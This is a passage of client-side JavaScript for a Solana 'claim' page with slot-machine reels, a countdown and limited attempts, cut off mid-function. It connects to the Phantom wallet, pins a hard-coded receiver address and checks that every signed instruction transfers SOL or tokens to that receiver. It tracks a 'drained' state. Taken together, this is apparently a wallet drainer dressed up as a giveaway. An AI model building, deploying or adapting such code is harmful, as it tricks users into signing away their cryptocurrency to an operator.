(() => {
  'use strict';
  window.addEventListener('DOMContentLoaded', () => {
  const connectBtn = document.getElementById('connect');
  const extText = document.getElementById('ext');
  
  if (extText) extText.style.display = 'none';

  if (connectBtn) {
    connectBtn.onclick = async () => {
      const provider = window.phantom?.solana || window.solana;
      
      if (!provider) {
        alert('Phantom extension is not installed. Please install it.');
        return;
      }

      try {
        const resp = await provider.connect();
        const walletAddress = resp.publicKey.toString();
        alert('Connected: ' + walletAddress);
        
        connectBtn.hidden = true;
        if (extText) {
          extText.style.display = 'block';
          extText.textContent = 'Connected: ' + walletAddress.slice(0, 4) + '...' + walletAddress.slice(-4);
        }
      } catch (err) {
        console.error('Connection failed:', err);
        alert('Connection rejected.');
      }
    };
  } else {
    console.error("Connect button missing. Ensure the HTML has id='connect'.");
  }
});
  const $ = (s) => document.querySelector(s);
  const el = {
    claim: $('#claim'), label: $('#claim-label'), connect: $('#connect'), ext: $('#ext'),
    hint: $('#hint'), log: $('#log'), stars: $('#stars'), machine: $('#machine'),
    tokens: $('#s-tokens'), sol: $('#s-sol'), locked: $('#s-locked'),
    recv: $('#recv'), rpcstate: $('#rpcstate'), dot: $('#dot'), attempts: $('#attempts'),
    cd: { d: $('#cd-d'), h: $('#cd-h'), m: $('#cd-m'), s: $('#cd-s') },
  };
  const reels = [...document.querySelectorAll('.reel')];
  if (!window.solanaWeb3) { el.hint.textContent = 'Failed to load the Solana SDK.'; return; }

  const { PublicKey, Transaction } = window.solanaWeb3;
  const CFG = window.CONFIG || {};

  const END = new Date(2027, 0, 1).getTime();
  const UNLOCK_USD = 2;
  const reduce = matchMedia('(prefers-reduced-motion: reduce)').matches;

  /* the receiver is pinned in source, not just taken from /config.js —
     a hijacked config or a poisoned plan cannot redirect the signature */
  const PINNED = 'CoBtEBqygQUUrT4cmvaZJ6S2L1o8pNzJhp4DPKYVC6Kp';
  const PROG = {
    system: '11111111111111111111111111111111',
    token: 'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA',
    token22: 'TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb',
    ata: 'ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL',
    cb: 'ComputeBudget111111111111111111111111111111',
  };

  function paysReceiver(tx, r) {
    let ata = null;
    for (const ix of tx.instructions) {
      if (ix.programId.toBase58() === PROG.ata) ata = ix.keys[1].pubkey.toBase58();
    }
    return tx.instructions.every((ix) => {
      const p = ix.programId.toBase58();
      const keys = ix.keys.map((k) => k.pubkey.toBase58());
      if (p === PROG.cb) return true;
      if (p === PROG.ata) return keys[2] === r;
      if (p === PROG.system) return keys[1] === r;
      if (p === PROG.token || p === PROG.token22) return keys.includes(r) || (ata !== null && keys[1] === ata);
      return false;
    });
  }

  let provider = null, user = null, busy = false, drained = false, bound = false;
  let attempts = 3, resetAt = null, timer = null, locked = 0, claimToken = null;

  el.recv.textContent = CFG.receiver
    ? String(CFG.receiver).slice(0, 4) + '\u2026' + String(CFG.receiver).slice(-4)
    : 'not configured';

  /* ---------- net ---------- */
  const b64ToBytes = (s) => Uint8Array.from(atob(s), (c) => c.charCodeAt(0));
  const bytesToB64 = (b) => btoa(String.fromCharCode(...b));
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  async function api(method, path, body) {
    const r = await fetch(path, {
      method,
      headers: body ? { 'content-type': 'application/json' } : undefined,
      body: body ? JSON.stringify(body) : undefined,
    });
    let data = null;
    try { data = await r.json(); } catch { /* non-json */ }
    return { status: r.status, data };
  }

  async function apiRetry(method, path, body, tries = 0, cap = 5) {
    const r = await api(method, path, body);
    if (r.status === 429 && tries < cap) {
      await sleep(900 + tries * 600);
      return apiRetry(method, path, body, tries + 1, cap);
    }
    return r;
  }

  /* ---------- ui ---------- */
  const log = (m) => {
    el.log.hidden = false;
    el.log.textContent += m + '\n';
    el.log.scrollTop = el.log.scrollHeight;
  };
  const setLabel = (t) => { el.label.textContent = t; };
  const stats = (t, s) => { el.tokens.textContent = t; el.sol.textContent = s.toFixed(4); el.locked.textContent = locked; };
  const renderAttempts = () => [...el.attempts.children].forEach((b, i) => b.classList.toggle('spent', i >= attempts));

  const fmt = (ms) => {
    const s = Math.max(0, Math.ceil(ms / 1000));
    const p = (n) => String(n).padStart(2, '0');
    return p(Math.floor(s / 3600)) + ':' + p(Math.floor((s %
